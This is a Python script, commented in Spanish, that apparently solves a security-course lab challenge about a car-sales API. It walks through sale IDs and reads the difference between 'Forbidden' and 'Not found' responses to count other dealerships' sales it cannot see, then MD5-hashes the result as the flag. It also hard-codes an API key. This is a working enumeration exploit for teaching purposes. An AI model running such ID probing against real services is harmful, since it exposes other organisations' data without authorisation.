#!/usr/bin/env python3
# Lab "Venta de autos": cuenta las ventas del 01/10/2025 de las otras concesionarias.
# La API no me deja leer las ventas ajenas, pero responde distinto segun el ID:
#   200        -> venta mia
#   Forbidden  -> venta de otra concesionaria (existe pero no la veo) -> cuenta
#   Not found  -> no hay venta en ese ID -> no cuenta
# Los bordes del dia los marcan las ventas que dejo el "companero hacker" el 30/09 y el 02/10.

import requests
import hashlib

BASE = "https://chl-12e83601-43ce-44eb-ba57-d6da705f00b0-venta-de-autos.softwareseguro.com.ar"
FECHA = "2025-10-01"
API_KEY = "55f53057-d320-4bec-8447-0ba940740595"
CF_CLEARANCE = "PEGAR_COOKIE_CF_CLEARANCE"   # sacala de DevTools; si expira, actualizala

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0", "X-API-Key": API_KEY})
s.cookies.update({"cf_clearance": CF_CLEARANCE})


def clasificar(id_):
    r = s.get(f"{BASE}/api/venta/{id_}", timeout=20)
    t = r.text.lower()
    if r.status_code == 200 and "forbidden" not in t and "not found" not in t:
        return "mia", r.json().get("fecha_venta")
    if "forbidden" in t:
        return "ajena", None
    return "no_existe", None


# Mis ventas del dia, para saber por donde arranca el rango
mias = s.get(f"{BASE}/api/ventas?fecha={FECHA}", timeout=20).json()
ids_mios = sorted(int(v["id"]) for v in mias)
print(f"Ventas propias: {len(ids_mios)} (IDs {ids_mios[0]}..{ids_mios[-1]})")

# Recorro un rango amplio clasificando cada ID
fechas_accesibles = {}
ajenas, no_existen = [], []
for i in range(ids_mios[0] - 15, ids_mios[-1] + 15):
    estado, fecha = clasificar(i)
    if estado == "mia":
        fechas_accesibles[i] = fecha
    elif estado == "ajena":
        ajenas.append(i)
    else:
        no_existen.append(i)

# Los bordes del dia: ultima venta accesible de antes y primera de despues
borde_bajo = max(i for i, f in fechas_accesibles.items() if f < FECHA)
borde_alto = min(i for i, f in fechas_accesibles.items() if f > FECHA)
inicio, fin = borde_bajo + 1, borde_alto - 1

# Solo las ajenas que caen dentro del dia
ajenas_dia = [i for i in ajenas if inicio <= i <= fin]
cantidad = len(ajenas_dia)
ultimo_id = max(ajenas_dia)
resultado = f"{cantidad}{ultimo_id}"

print(f"Dia {FECHA}: IDs {inicio}..{fin}")
print(f"Ventas de otras concesionarias: {cantidad}")
print(f"Ultimo ID ajeno: {ultimo_id}")
print(f"MD5({resultado}) = {hashlib.md5(resultado.encode()).hexdigest()}")
